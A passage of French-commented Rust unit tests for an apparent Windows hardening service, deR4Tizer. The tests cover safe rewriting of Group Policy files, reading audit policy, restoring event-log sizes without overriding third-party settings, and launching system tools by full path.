    for x in ["retablir_valeur(", "in &audit_tiers {", "in &audit_remis {", "remettre_valeurs(&valeurs_a_remettre)"] {
        assert!(entre.contains(x), "{x}");
    }
    let apres = &corps[fin..];
    let gardees = apres.find("annulees.iter().filter(|(_, o)| a_reverifier(o))").expect("règles non vérifiées gardées");
    assert!(gardees < apres.find("ecrire_sauvegarde(&sauvegarde)").unwrap(), "avant d'écrire la sauvegarde");
    assert!(apres.contains("{non_remises_txt}{laissees_txt}"), "valeurs laissées citées");
}

#[test]
fn audit_s_d2_s_d3_copie_interrompue_refusee_dans_tous_les_modes() {
    // S-D2, S-D3 : copie présente et fichier absent ou différent : refus, même quand le fichier serait remplacé d'un
    // bloc (droits hérités) ou créé ; copie identique : l'écriture a lieu et la copie ne reste pas
    use crate::baseline::{refus_copies, FICHIERS_GPO};
    use crate::gpo::ecrire_d_un_bloc;
    let racine = dossier_gpo_test("copies");
    assert_eq!(refus_copies(&racine), Ok(()), "aucun fichier");
    for (src, nom) in FICHIERS_GPO {
        let f = racine.join(src);
        let copie = f.with_file_name(format!("{nom}.d4t.orig"));
        std::fs::create_dir_all(f.parent().unwrap()).unwrap();
        std::fs::write(&copie, b"avant").unwrap();
        for contenu in [None, Some(b"".as_slice()), Some(b"autre".as_slice())] {
            match contenu {
                None => { let _ = std::fs::remove_file(&f); }
                Some(c) => std::fs::write(&f, c).unwrap(),
            }
            for e in [refus_copies(&racine).expect_err("refus avant toute écriture"), ecrire_d_un_bloc(&f, b"neuf").expect_err("refus à l'écriture")] {
                assert!(e.contains(&format!("{nom}.d4t.orig")) && e.contains("CONTENU") && e.contains("retirer la copie"), "{e}");
            }
            assert_eq!(std::fs::read(&f).ok().as_deref(), contenu, "{nom} inchangé");
            assert_eq!(std::fs::read(&copie).unwrap(), b"avant");
        }
        // Témoins : identique, puis sans copie
        std::fs::write(&f, b"avant").unwrap();
        assert_eq!(refus_copies(&racine), Ok(()));
        ecrire_d_un_bloc(&f, b"neuf").unwrap();
        assert!(std::fs::read(&f).unwrap() == b"neuf" && !copie.exists(), "écrit, copie retirée");
        assert_eq!(refus_copies(&racine), Ok(()));
    }
    // S-D9 : temporaire de la copie retiré, motif exact seulement
    use crate::gpo::est_voisin_orphelin;
    assert!(est_voisin_orphelin("Registry.pol.d4t.tmp-1234", "Registry.pol"));
    for n in ["Registry.pol.d4t.tmp-", "Registry.pol.d4t.tmp-12a", "Registry.pol.d4t.tmp-12.x", "Registry.pol.d4t.orig", "gpt.ini.d4t.tmp-1"] {
        assert!(!est_voisin_orphelin(n, "Registry.pol"), "{n}");
    }
    let _ = std::fs::remove_dir_all(&racine);
}

#[test]
fn audit_r_1_audit_lu_en_bits_jamais_en_texte() {
    // Relecture du lot D, R-1 (D-08) : le réglage d'audit est lu en bits (AuditQuerySystemPolicy), dans toutes les
    // langues ; bits inattendus ou échec de lecture : illisible, jamais « aucun »
    use crate::gpo::{audit_effectif, guid_u128, valeur_audit};
    // POLICY_AUDIT_EVENT_UNCHANGED (0), SUCCESS (1), FAILURE (2), NONE (4)
    for (bits, v) in [(0, Some(0)), (1, Some(1)), (2, Some(2)), (3, Some(3)), (4, Some(0)), (5, None), (6, None), (7, None), (8, None), (u32::MAX, None)] {
        assert_eq!(valeur_audit(bits), v, "{bits}");
    }
    assert_eq!(guid_u128("{0CCE922B-69AE-11D9-BED3-505054503030}"), Some(0x0CCE922B_69AE_11D9_BED3_505054503030));
    assert_eq!(guid_u128("{0cce922b-69ae-11d9-bed3-505054503030}"), Some(0x0CCE922B_69AE_11D9_BED3_505054503030));
    for g in ["", "0CCE922B-69AE-11D9-BED3-505054503030", "{0CCE922B-69AE-11D9-BED3-50505450303}", "{+CCE922B-69AE-11D9-BED3-505054503030}", "{é}"] {
        assert_eq!(guid_u128(g), None, "{g}");
        assert_eq!(audit_effectif(g), None, "{g} : illisible");
    }
    crate::tests::torturer_texte("{0CCE922B-69AE-11D9-BED3-505054503030}", &mut |g| { let _ = guid_u128(g); });
    // Plus aucune lecture de texte pour décider : ni auditpol /get, ni libellé ; une seule fonction pour l'application,
    // l'annulation et la conformité
    let g = include_str!("gpo.rs");
    assert!(!g.contains("\"/get\"") && !g.contains("chec\")"), "aucun libellé lu");
    let b = include_str!("baseline.rs");
    assert!(b.matches("gpo::audit_effectif(").count() >= 4 && !b.contains("audit_effectif_sur"), "une seule lecture");
    // Appel réel (F-4), tolérant : illisible sans les droits, sinon 0..3 ; plusieurs fois, la mémoire est rendue
    for _ in 0..3 {
        let v = audit_effectif("{0CCE922B-69AE-11D9-BED3-505054503030}");
        assert!(v.is_none() || v.is_some_and(|v| v <= 3), "{v:?}");
    }
    // Droits : appel direct, puis SeSecurityPrivilege sur ce fil seulement ; mémoire rendue
    let n = include_str!("natif.rs");
    let d = n.find("pub fn politique_audit(").expect("lecture en bits");
    let corps = &n[d..d + n[d..].find("\n/// Refus d'une pose d'audit").unwrap()];
    assert!(corps.contains("avec_privilege(\"SeSecurityPrivilege\"") && corps.contains("AuditFree("));
    // Sauvegarde v4.4 à origine douteuse (0 lu dans une langue inconnue) : valeur autre que celle posée, laissée
    use crate::baseline::{decision_annulation_audit, Decision};
    assert_eq!(decision_annulation_audit(1, 0, 3), Decision::Laisser, "origine réelle 2 : laissée et citée");
}

#[test]
fn audit_r_4_copie_identique_retiree_a_l_operation_suivante() {
    // Relecture du lot D, R-4 : une copie identique au fichier est retirée dès l'opération suivante, même si ce fichier
    // n'est pas réécrit ; sinon un changement ultérieur par un tiers la rendrait différente (refus)
    use crate::baseline::{retirer_copies, FICHIERS_GPO};
    let racine = dossier_gpo_test("copies-identiques");
    retirer_copies(&racine);
    for (src, nom) in FICHIERS_GPO {
        let f = racine.join(src);
        let copie = f.with_file_name(format!("{nom}.d4t.orig"));
        std::fs::create_dir_all(f.parent().unwrap()).unwrap();
        std::fs::write(&f, b"contenu").unwrap();
        std::fs::write(&copie, b"autre").unwrap();
        retirer_copies(&racine);
        assert!(copie.exists(), "témoin : {nom}, copie différente gardée");
        std::fs::write(&copie, b"contenu").unwrap();
        retirer_copies(&racine);
        assert!(!copie.exists() && std::fs::read(&f).unwrap() == b"contenu", "{nom} : copie identique retirée, fichier intact");
        std::fs::write(&copie, b"contenu").unwrap();
        std::fs::remove_file(&f).unwrap();
        retirer_copies(&racine);
        assert!(copie.exists(), "témoin : {nom} absent, copie gardée");
    }
    let b = include_str!("baseline.rs");
    let d = b.find("fn lire_gpo_avant_ecriture(").unwrap();
    let corps = &b[d..d + b[d..].find("\n}").unwrap()];
    assert!(corps.find("retirer_copies(&gpo::racine());").expect("retirées") > corps.find("gpo::lire_audit(vide.audit)?").unwrap(), "une fois tout accepté");
    let _ = std::fs::remove_dir_all(&racine);
}

/// Fichier verrouillé sur un octet par un autre handle (LockFileEx) : l'ouverture et la troncature réussissent,
/// l'écriture qui touche cet octet échoue. Partagé : la lecture reste possible
fn verrouiller_octet(f: &std::path::Path, position: u32, exclusif: bool) -> std::fs::File {
    use std::os::windows::io::AsRawHandle;
    use windows::Win32::Foundation::HANDLE;
    use windows::Win32::Storage::FileSystem::{LockFileEx, LOCK_FILE_FLAGS};
    let h = std::fs::File::open(f).unwrap();
    let mut o = windows::Win32::System::IO::OVERLAPPED::default();
    o.Anonymous.Anonymous.Offset = position;
    // LOCKFILE_FAIL_IMMEDIATELY (1), LOCKFILE_EXCLUSIVE_LOCK (2)
    unsafe { LockFileEx(HANDLE(h.as_raw_handle()), LOCK_FILE_FLAGS(if exclusif { 3 } else { 1 }), 0, 1, 0, &mut o).expect("verrou posé") };
    h
}

/// Registry.pol d'essai à DACL explicite, que ecrire_d_un_bloc réécrit en place (témoin vérifié)
fn pol_a_dacl_explicite(d: &std::path::Path, contenu: &[u8]) -> std::path::PathBuf {
    use crate::gpo::{mode_ecriture, ModeEcriture};
    use crate::natif::lire_securite;
    let f = d.join("Registry.pol");
    std::fs::write(&f, contenu).unwrap();
    assert!(crate::protection::icacls(&[&f.to_string_lossy(), "/grant", "*S-1-5-32-546:(RX)"]));
    let temoin = d.join("temoin");
    std::fs::write(&temoin, b"x").unwrap();
    assert!(lire_securite(&f).is_some(), "droits lisibles");
    assert_eq!(mode_ecriture(lire_securite(&f).as_ref(), lire_securite(&temoin).as_ref()), ModeEcriture::EnPlace, "témoin : réécriture en place");
    std::fs::remove_file(&temoin).unwrap();
    f
}

#[test]
fn audit_d_17_reecriture_en_place_garde_l_original() {
    // Audit du 2026-11-29, D-17 : la réécriture en place tronque le fichier avant d'écrire ; l'original est copié et
    // relu avant, puis remis si l'écriture échoue ; s'il ne peut pas l'être, la copie reste
    use crate::gpo::ecrire_d_un_bloc;
    use crate::natif::lire_securite;
    const VERROU: u32 = 1 << 20;
    let gros = vec![b'x'; VERROU as usize + 16];
    let (_, o) = pol_exemple();
    let d = dossier_gpo_test("enplace");
    let f = pol_a_dacl_explicite(&d, &o);
    let copie = d.join("Registry.pol.d4t.orig");
    let droits = lire_securite(&f).unwrap();
    // Témoin : sans échec, le contenu est remplacé, les droits restent, aucune copie ne reste
    ecrire_d_un_bloc(&f, b"nouveau").unwrap();
    assert_eq!(std::fs::read(&f).unwrap(), b"nouveau");
    assert_eq!(lire_securite(&f).unwrap().aces, droits.aces, "droits inchangés");
    assert_eq!(std::fs::read_dir(&d).unwrap().count(), 1, "aucune copie laissée");
    ecrire_d_un_bloc(&f, &o).unwrap();
    // Écriture en échec après la troncature (octet verrouillé que seul le nouveau contenu atteint) : original remis
    {
        let _verrou = verrouiller_octet(&f, VERROU, true);
        let e = ecrire_d_un_bloc(&f, &gros).unwrap_err();
        assert_eq!(std::fs::read(&f).unwrap(), o, "contenu d'origine remis : {e}");
        assert!(e.contains("contenu d'origine remis"), "{e}");
        assert!(!copie.exists(), "original remis et relu : copie retirée");
    }
    assert_eq!(lire_securite(&f).unwrap().aces, droits.aces, "droits inchangés");
    // Original illisible (octet verrouillé en exclusif) : refus avant la troncature
    {
        let _verrou = verrouiller_octet(&f, 0, true);
        assert!(ecrire_d_un_bloc(&f, b"nouveau").unwrap_err().contains("fichier inchangé"));
    }
    assert_eq!(std::fs::read(&f).unwrap(), o, "jamais tronqué sans copie");
    // Remise impossible elle aussi (octet 0 verrouillé partagé : lisible, jamais écrit) : la copie reste et c'est dit
    {
        let _verrou = verrouiller_octet(&f, 0, false);
        let e = ecrire_d_un_bloc(&f, b"nouveau").unwrap_err();
        assert!(e.contains("Registry.pol.d4t.orig"), "copie citée : {e}");
        assert!(std::fs::read(&f).unwrap().is_empty(), "témoin : le fichier est bien resté tronqué");
    }
    assert_eq!(std::fs::read(&copie).unwrap(), o, "contenu d'origine gardé dans la copie");
    let s = lire_securite(&copie).unwrap();
    assert!(s.protege && !s.aces.is_empty(), "copie à droits propres");
    assert!(s.aces.iter().all(|a| ["S-1-5-18", "S-1-5-32-544", "S-1-3-4"].contains(&a.sid.as_str())), "copie réservée : {:?}", s.aces);
    // Copie d'une réécriture interrompue : jamais écrasée, rien n'est écrit tant qu'elle diffère du fichier
    let e = ecrire_d_un_bloc(&f, b"nouveau").unwrap_err();
    assert!(e.contains("Registry.pol.d4t.orig") && e.contains("fichier inchangé"), "{e}");
    assert_eq!(std::fs::read(&copie).unwrap(), o);
    assert!(std::fs::read(&f).unwrap().is_empty());
    // Original remis par l'administrateur : copie identique, l'écriture reprend et la copie est retirée
    std::fs::write(&f, &o).unwrap();
    ecrire_d_un_bloc(&f, b"nouveau").unwrap();
    assert_eq!(std::fs::read(&f).unwrap(), b"nouveau");
    assert!(!copie.exists());
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn audit_d_17_fichier_vide_refuse_si_des_regles_sont_appliquees() {
    // D-17 : un fichier de la GPO vide alors que deR4Tizer l'a écrit a pu être tronqué : refus, jamais « aucune
    // stratégie ». D-01 : jugé par fichier ; audit.csv seulement si une règle d'audit est appliquée ; vide dès l'origine
    // (première application en échec) : admis
    use crate::baseline::vides_admis;
    use crate::gpo::{lire_audit_si, lire_gpt_si, marquer_gpt_si, modifier_pol_si, VideAdmis};
    let origine = dossier_gpo_test("vide-origine");
    let regle = |m: &str| vec![(m.to_string(), Some("0".to_string()))];
    let (reg, aud) = (regle(r"reg|SOFTWARE\X|Y"), regle("audit|{G}|N"));
    let admis = |l: &[&Vec<(String, Option<String>)>]| vides_admis(&origine, l.iter().map(|r| r.as_slice()));
    assert_eq!(admis(&[]), VideAdmis { pol: true, gpt: true, audit: true }, "aucune règle appliquée");
    assert_eq!(admis(&[&reg]), VideAdmis { pol: false, gpt: false, audit: true }, "audit.csv jamais écrit par deR4Tizer");
    assert_eq!(admis(&[&reg, &aud]), VideAdmis { pol: false, gpt: false, audit: false });
    for n in ["Registry.pol", "gpt.ini", "audit.csv"] {
        std::fs::write(origine.join(n), b"plein").unwrap();
    }
    assert_eq!(admis(&[&aud]), VideAdmis { pol: false, gpt: false, audit: false }, "plein à l'origine");
    std::fs::write(origine.join("Registry.pol"), b"").unwrap();
    assert_eq!(admis(&[&aud]), VideAdmis { pol: true, gpt: false, audit: false }, "vide à l'origine : admis");
    // S-D5 : la lecture fusionnée elle-même refuse le vide, rien n'est écrit, et le message dit la sortie
    let d = dossier_gpo_test("vide");
    let f = d.join("Registry.pol");
    let notre = crate::gpo::EntreePol::dword(r"Software\X", "Y", 1);
    std::fs::write(&f, b"").unwrap();
    for e in [
        modifier_pol_si(&f, &[notre.clone()], &[], false).unwrap_err(),
        marquer_gpt_si(&f, false, false).unwrap_err(),
        lire_gpt_si(&f, false).unwrap_err(),
        lire_audit_si(&f, false).unwrap_err(),
    ] {
        assert!(e.contains("Registry.pol vide") && e.contains("retirer le fichier vide"), "{e}");
    }
    assert!(std::fs::read(&f).unwrap().is_empty(), "rien n'est écrit");
    assert_eq!(modifier_pol_si(&f, &[notre.clone()], &[], true), Ok(vec![]), "témoin : vide admis");
    assert_eq!(modifier_pol_si(&f, &[notre.clone()], &[], false), Ok(vec![]), "témoin : plein");
    assert_eq!(modifier_pol_si(&d.join("absent.pol"), &[notre], &[], false), Ok(vec![]), "témoin : absent");
    let _ = std::fs::remove_dir_all(&d);
    let _ = std::fs::remove_dir_all(&origine);
}

#[test]
fn audit_d_18_audit_renforce_par_un_tiers_laisse() {
    // Audit du 2026-11-29, D-18 : l'audit n'est remis à l'origine que si la valeur actuelle est celle posée (origine et
    // réglage de la règle) ou déjà l'origine ; sinon elle est laissée
    use crate::baseline::{annuler_ligne_audit, decision_annulation_audit, Decision};
    assert_eq!(decision_annulation_audit(1, 0, 1), Decision::RemettreOrigine, "actuelle = posée");
    assert_eq!(decision_annulation_audit(1, 2, 3), Decision::RemettreOrigine, "posée = origine et réglage");
    assert_eq!(decision_annulation_audit(3, 1, 1), Decision::RemettreOrigine, "déjà l'origine");
    assert_eq!(decision_annulation_audit(1, 0, 3), Decision::Laisser, "renforcée par un tiers");
    assert_eq!(decision_annulation_audit(3, 1, 2), Decision::Laisser, "changée par un tiers");
    // Ligne d'audit.csv : même décision ; la ligne remise à 0 est retirée, celles d'autres outils restent
    const GUID: &str = "{0CCE921D-69AE-11D9-BED3-505054503030}";
    let tiers = ("{0CCE9215-69AE-11D9-BED3-505054503030}".to_string(), "Audit Logon".to_string(), 0);
    let lignes = |v: u32| vec![tiers.clone(), (GUID.to_string(), "Audit File System".to_string(), v)];
    let mut l = lignes(1);
    assert_eq!(annuler_ligne_audit(&mut l, &GUID.to_lowercase(), 1, 0), None);
    assert_eq!(l, vec![tiers.clone()], "ligne posée retirée, « aucun audit » d'un autre outil gardé");
    let mut l = lignes(3);
    assert_eq!(annuler_ligne_audit(&mut l, GUID, 1, 2), None);
    assert_eq!(l, lignes(2), "origine remise");
    let mut l = lignes(3);
    assert_eq!(annuler_ligne_audit(&mut l, GUID, 1, 0), Some(3), "renforcée par un tiers : rendue pour être citée");
    assert_eq!(l, lignes(3), "et laissée");
    let mut l = vec![tiers.clone()];
    assert_eq!(annuler_ligne_audit(&mut l, GUID, 1, 2), None);
    assert_eq!(l, vec![tiers.clone()], "ligne absente : rien n'est ajouté");
    // Câblage : valeur lue et décision prise avant auditpol ; illisible : règle gardée et dite ; valeur du tiers relue
    // (et rétablie au besoin) après gpupdate, citée, un échec garde la règle
    let src = include_str!("baseline.rs");
    let d = src.find("pub fn annuler(").unwrap();
    let corps = &src[d..d + src[d..].find("\npub fn ").unwrap()];
    let branche = &corps[corps.find("[\"audit\", guid, _] => {").unwrap()..corps.find("[\"journal\", canal] => {").unwrap()];
    let lue = branche.find("gpo::audit_effectif(guid) else {").expect("valeur actuelle lue");
    // S-D7 : origine absente ou hors de 0..3 : pas de remise, citée, jamais 0
    use crate::baseline::{message_origines, origine_audit};
    for (v, attendu) in [(Some("0"), Some(0)), (Some(" 3 "), Some(3)), (Some("4"), None), (Some("-1"), None), (Some("abc"), None), (None, None)] {
        assert_eq!(origine_audit(v), attendu, "{v:?}");
    }
    assert!(message_origines(&[]).is_empty() && message_origines(&["audit.x".into()]).contains("audit.x"));
    let origine = branche.find("origine_audit(valeur.as_deref()) else {").expect("origine vérifiée");
    let inutilisable = &branche[origine..origine + branche[origine..].find("continue;").unwrap()];
    assert!(origine < lue && inutilisable.contains("remise = false;") && inutilisable.contains("origines.push("), "règle gardée et dite");
    let decision = branche.find("decision_annulation_audit(reglage, avant, actuelle) == Decision::Laisser").expect("décision");
    let pose = branche.find("poser_audit(guid, avant)").expect("remise");
    assert!(lue < decision && decision < pose, "lue, décidée, puis remise");
    let illisible = &branche[lue..lue + branche[lue..].find("continue;").unwrap()];
    assert!(illisible.contains("remise = false;") && illisible.contains("illisibles.push("), "illisible : règle gardée et dite");
    assert!(branche.contains("audit_tiers.push("), "valeur du tiers gardée pour être rétablie");
    assert!(!corps.contains("audit.lignes.retain(|l| l.2 != 0)"), "lignes d'autres outils jamais retirées");
    let gp = corps.find("let echec_gpupdate = gpo::gpupdate().err();").unwrap();
    let boucle = corps.find("in &audit_tiers {").expect("rétablie après gpupdate");
    assert!(boucle > gp, "après gpupdate");
    let apres = &corps[boucle..];
    let apres = &apres[..apres.find("let laissees_txt").expect("avant le message")];
    assert!(apres.contains("laissees.push(") && apres.contains("tiers_echecs.push(("), "citée, ou échec retenu");
}

#[test]
fn audit_d_18_taille_de_journal_jamais_reduite_sous_celle_d_un_tiers() {
    // D-18 : la taille d'origine n'est remise que si la taille actuelle est celle posée ou déjà l'origine ; une taille
    // plus grande que celle de la règle (journal ou stratégie d'un tiers) n'est jamais réduite
    use crate::baseline::{strategie_taille_tiers, taille_a_remettre};
    use crate::gpo::EntreePol;
    const CIBLE: u32 = 1_048_576;
    const MO: u64 = 1024 * 1024;
    assert_eq!(taille_a_remettre(CIBLE, 20 * MO, 1024 * MO, None), Some(20 * MO), "actuelle = posée");
    assert_eq!(taille_a_remettre(CIBLE, 20 * MO, 20 * MO, None), Some(20 * MO), "déjà l'origine");
    assert_eq!(taille_a_remettre(CIBLE, 4096 * MO, 4096 * MO, None), Some(4096 * MO), "déjà l'origine, plus grande que la règle");
    assert_eq!(taille_a_remettre(CIBLE, 20 * MO, 4096 * MO, None), None, "agrandie par un tiers");
    assert_eq!(taille_a_remettre(CIBLE, 20 * MO, 512 * MO, None), None, "changée par un tiers");
    assert_eq!(taille_a_remettre(CIBLE, 20 * MO, 1024 * MO, Some(4_194_304)), None, "stratégie d'un tiers plus grande, pas encore relue par Windows");
    assert_eq!(taille_a_remettre(CIBLE, 20 * MO, 1024 * MO, Some(20_480)), Some(20 * MO));
    assert_eq!(taille_a_remettre(CIBLE, 20 * MO, 1024 * MO, Some(u64::MAX)), None, "aucun débordement");
    // D-04 (c) : stratégie d'un tiers entre l'origine et la règle : jamais en dessous ; plus petite que l'origine : l'origine
    assert_eq!(taille_a_remettre(CIBLE, 20 * MO, 1024 * MO, Some(524_288)), Some(512 * MO), "512 Mo d'un tiers");
    assert_eq!(taille_a_remettre(CIBLE, 20 * MO, 1024 * MO, Some(1_024)), Some(20 * MO));
    // D-04 (a) : stratégie d'un tiers dans Registry.pol seul (gpupdate pas encore passé) ; la valeur de la règle n'en est pas une
    let cle = r"SOFTWARE\Policies\Microsoft\Windows\EventLog\Security";
    let pol = |v: u32| vec![EntreePol::dword(cle, "MaxSize", v)];
    assert_eq!(strategie_taille_tiers(&pol(CIBLE), cle, CIBLE, None), None, "valeur de la règle");
    assert_eq!(strategie_taille_tiers(&pol(4_194_304), &cle.to_lowercase(), CIBLE, None), Some(4_194_304));
    assert_eq!(strategie_taille_tiers(&pol(20_480), cle, CIBLE, Some("524288")), Some(524_288), "la plus grande");
    assert_eq!(strategie_taille_tiers(&[], cle, CIBLE, Some("abc")), None);
    assert_eq!(strategie_taille_tiers(&[EntreePol::texte(cle, "MaxSize", "9")], cle, CIBLE, None), None, "type texte : pas une taille");
    // Câblage : taille lue et décidée avant wevtutil ; illisible : règle gardée et dite
    let src = include_str!("baseline.rs");
    let d = src.find("pub fn annuler(").unwrap();
    let corps = &src[d..d + src[d..].find("\npub fn ").unwrap()];
    let branche = &corps[corps.find("[\"taille\", canal] => {").unwrap()..];
    let branche = &branche[..branche.find("_ => {}").unwrap()];
    let lue = branche.find("lire_taille_journal(canal) else {").expect("taille actuelle lue");
    // D-04 (b) : stratégie MaxSize illisible : rien n'est touché
    let reg = &corps[corps.find("LectureRegistre::Illisible(e) => {").unwrap()..];
    assert!(reg[..reg.find("continue;").unwrap()].contains("tailles_illisibles.extend(canal_taille(cle, nom));"), "stratégie illisible retenue");
    let retenue = branche.find("if tailles_illisibles.iter().any(").expect("stratégie illisible relue");
    let bloc = &branche[retenue..retenue + branche[retenue..].find("continue;").unwrap()];
    assert!(bloc.contains("remise = false;") && retenue < branche.find("wevtutil.exe").unwrap());
    let decision = branche.find("taille_a_remettre(ko, t, actuelle, strategie_taille_tiers(&pol, cle_taille, ko, registre))").expect("décision");
    assert!(lue < decision && decision < branche.find("wevtutil.exe").unwrap(), "lue, décidée, puis remise");
    let illisible = &branche[lue..lue + branche[lue..].find("continue;").unwrap()];
    assert!(illisible.contains("remise = false;") && illisible.contains("illisibles.push("), "illisible : règle gardée et dite");
    assert!(branche.contains("laissees.push("), "laissée : citée");
}

#[test]
fn dl_4_taille_du_journal_relue_apres_gpupdate() {
    // DL-4 (essai VM du 2026-11-30) : wevtutil passé pendant que la stratégie s'applique encore laisse la taille effective
    // à celle de la règle : elle est relue après gpupdate, remise au besoin, et jamais dite rendue sans relecture
    use crate::baseline::{message_tailles, suite_taille, LectureRegistre::*, SuiteTaille::*};
    const CIBLE: u32 = 1_048_576;
    const MO: u64 = 1024 * 1024;
    let s = |relue: Option<u64>, st: &crate::baseline::LectureRegistre| suite_taille(CIBLE, 20 * MO, relue, st);
    assert_eq!(s(Some(1024 * MO), &Absente), Relancer, "taille de la règle encore effective");
    assert_eq!(s(Some(20 * MO), &Absente), Rendue);
    assert!(matches!(s(None, &Absente), NonRendue(_)), "illisible : jamais rendue");
    assert!(matches!(s(Some(1024 * MO), &Illisible("x".into())), NonRendue(_)), "stratégie illisible : rien n'est touché");
    assert_eq!(s(Some(20 * MO), &Illisible("x".into())), Rendue, "déjà rendue");
    // D-18, D-04 : jamais sous la taille d'un tiers, posée pendant l'annulation comprise
    assert_eq!(s(Some(512 * MO), &Absente), Laisser, "changée par un tiers");
    assert_eq!(s(Some(4096 * MO), &Absente), Laisser, "agrandie par un tiers");
    assert_eq!(s(Some(1024 * MO), &Valeur("524288".into())), Laisser, "stratégie d'un tiers plus grande que l'origine");
    assert_eq!(s(Some(1024 * MO), &Valeur("10240".into())), Relancer, "stratégie d'un tiers plus petite");
    assert_eq!(s(Some(1024 * MO), &Valeur(CIBLE.to_string())), Relancer, "stratégie de la règle pas encore retirée : essayée, puis relue");
    assert_eq!(s(Some(1024 * MO), &Valeur(u64::MAX.to_string())), Laisser, "aucun débordement");
    assert!(matches!(s(Some(1024 * MO), &Valeur("abc".into())), NonRendue(_)), "stratégie non comprise");
    assert_eq!(suite_taille(CIBLE, 1024 * MO, Some(1024 * MO), &Absente), Rendue, "origine égale à la règle");
    let m = message_tailles(&["Security : 1 octet".to_string()]);
    assert!(m.contains("Security : 1 octet") && m.contains("redémarrage"), "{m}");
    // Câblage : après gpupdate, avant la fin ; la règle n'est jamais gardée (forcer_tailles la reposerait au démarrage)
    let b = include_str!("baseline.rs");
    let d = b.find("pub fn annuler(").unwrap();
    let corps = &b[d..d + b[d..].find("\npub fn ").unwrap()];
    let gp = corps.find("let echec_gpupdate = gpo::gpupdate().err();").unwrap();
    let fin = corps.find("if echec_gpupdate.is_some() || !pas_remises.is_empty()").unwrap();
    assert!(corps[gp..fin].contains("rendre_tailles(&tailles_remises, &mut laissees)"), "relue après gpupdate");
    assert!(corps[fin..fin + 300].contains("!tailles_non_rendues.is_empty()"), "jamais « restaurées »");
    assert!(corps[fin..].contains("quoi.push(message_tailles(&tailles_non_rendues))"), "dite");
    assert!(!corps.contains("ids.extend(tailles"), "jamais gardée");
    let r = &b[b.find("fn rendre_tailles(").expect("relecture")..];
    let r = &r[..r.find("\n}").unwrap()];
    let lance = r.find("wevtutil.exe").unwrap();
    assert!(r.find("suite_taille(").unwrap() < lance && r[lance..].contains("lire_taille_journal(canal)"), "décidée, relancée, relue");
}

#[test]
fn audit_a_2_1_outils_systeme_par_chemin_complet() {
    // Audit du 2026-11-23, A-2-1 (gpo.rs et baseline.rs) : plus aucun programme lancé par son nom nu, qui serait
    // d'abord cherché dans le dossier de l'exécutable puis dans le PATH
    let appel = concat!("Command::new(", "\"");
    for (nom, source) in [("gpo", include_str!("gpo.rs")), ("baseline", include_str!("baseline.rs"))] {
        assert!(!source.contains(appel), "{nom}.rs lance un programme par son nom nu");
    }
    let p = crate::gpo::outil_systeme("wevtutil.exe");
    assert!(std::path::Path::new(&p).is_absolute() && p.to_lowercase().ends_with(r"\system32\wevtutil.exe"), "{p}");
    for o in ["wevtutil.exe", "auditpol.exe", "gpupdate.exe"] {
        assert!(std::path::Path::new(&crate::gpo::outil_systeme(o)).is_file(), "{o} introuvable dans System32");
    }
}

#[test]
fn audit_a_2_1_aucun_programme_par_nom_nu_dans_le_service() {
    // Audit du 2026-11-23, A-2-1 (reste) : tous les fichiers du service (hors fichiers de tests), pas une liste à tenir.
    // Un littéral sans « \ » passé à Command::new est cherché dans le dossier de l'exécutable puis dans le PATH
    let src = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("src");
    let appel = concat!("Command::new(", "\"");
    let mut fautes = Vec::new();
    for entree in std::fs::read_dir(&src).unwrap().flatten() {
        let nom = entree.file_name().to_string_lossy().to_string();
        if !nom.ends_with(".rs") || nom.starts_with("tests") {
            continue;
        }
        let source = std::fs::read_to_string(entree.path()).unwrap();
        for (i, _) in source.match_indices(appel) {
            let litteral: String = source[i + appel.len()..].chars().take_while(|c| *c != '"').collect();
            if !litteral.contains('\\') {
                fautes.push(format!("{nom} : {litteral}"));
            }
        }
    }
    assert!(fautes.is_empty(), "programmes lancés par leur nom nu : {fautes:?}");
    for o in ["curl.exe", "icacls.exe", "wevtutil.exe", "netsh.exe", "PING.EXE"] {
        let p = crate::natif::systeme32(o);
        assert!(std::path::Path::new(&p).is_absolute() && std::path::Path::new(&p).is_file(), "{p}");
    }
    assert_eq!(crate::gpo::outil_systeme("auditpol.exe"), crate::natif::systeme32("auditpol.exe"));
}

#[test]
fn baseline_b2_gestion_illisible_vaut_lecture_seule() {
    // Relecture de la baseline du 2026-11-20, B2 : seule une réponse complète vaut « non géré »
    use crate::baseline::{analyser_gestion, message_gestion, Gestion};
    assert_eq!(analyser_gestion(Some("False|0")), Gestion::NonGere);
    assert_eq!(analyser_gestion(Some("  false|0\r\n")), Gestion::NonGere);
    assert!(matches!(analyser_gestion(Some("True|0")), Gestion::Gere(m) if m.contains("domaine Active Directory")));
    assert!(matches!(analyser_gestion(Some("False|2")), Gestion::Gere(m) if m.contains("Intune")));
    assert!(matches!(analyser_gestion(Some("True|1")), Gestion::Gere(m) if m.contains("domaine Active Directory et Intune")));
    // lancement en échec, sortie vide ou mal formée : illisible, jamais « non géré »
    for s in [None, Some(""), Some("   "), Some("False"), Some("|0"), Some("False|"), Some("Faux|0"), Some("False|-1"), Some("False|abc"), Some("Erreur PowerShell")] {
        assert_eq!(analyser_gestion(s), Gestion::Illisible, "{s:?}");
    }
    assert!(message_gestion(&Gestion::NonGere).is_none());
    assert!(message_gestion(&Gestion::Illisible).unwrap().contains("lecture seule"));
    // mini-fuzz : aucune panique, et une sortie abîmée n'est jamais lue « non géré » sauf si elle est exactement bien formée
    crate::tests::torturer_texte("False|0", &mut |t| {
        let g = analyser_gestion(Some(t));
        if g == Gestion::NonGere {
            let (d, m) = t.trim().split_once('|').unwrap();
            assert!(d.trim().eq_ignore_ascii_case("false") && m.trim().parse::<u32>() == Ok(0), "{t:?}");
        }
    });
    // plus de cache à vie : appliquer relit la gestion à chaque fois
    let src = include_str!("baseline.rs");
    assert!(!src.contains("OnceLock<Option<String>>"), "plus de résultat figé pour la vie du service");
    let debut = src.find("pub fn appliquer(").unwrap();
    assert!(src[debut..debut + 200].contains("gestion_fraiche()"), "appliquer relit la gestion");
}

#[test]
fn baseline_s215_01_sauvegarde_illisible_jamais_ecrasee() {
    // Audit de #215, S215-01 : une sauvegarde présente mais illisible fait refuser l'opération avant toute écriture,
    // au lieu d'être lue vide puis écrasée
    use crate::baseline::decider_sauvegarde;
    assert_eq!(decider_sauvegarde::<Vec<u8>>(false, None), Ok(Vec::new()), "absente : vide");
    assert_eq!(decider_sauvegarde(true, Some(vec![1u8])), Ok(vec![1u8]), "présente et lisible");
    let e = decider_sauvegarde::<Vec<u8>>(true, None).unwrap_err();
